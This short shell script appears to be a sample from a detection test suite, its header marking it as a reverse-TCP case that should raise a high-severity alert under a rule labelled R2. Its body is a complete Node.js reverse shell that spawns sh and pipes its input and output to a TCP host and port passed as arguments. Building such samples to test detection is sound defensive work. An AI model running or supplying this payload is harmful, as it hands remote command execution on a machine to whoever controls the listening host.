#!/bin/sh
# @file node-pipe.sh
# @brief Node starts sh on pipes and copies between them and the connection.
# @author Santiago Caicedo
#
# source: revshells.com, node.js #2
# mode: reverse-tcp
# needs: node
# expect: alert
# rule: R2
# severity: high

exec node -e '(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("sh",[]);var client=new net.Socket();client.connect(Number(process.argv[2]),process.argv[1],function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});sh.on("exit",function(){process.exit(0);});return /a/;})();' "$1" "$2"
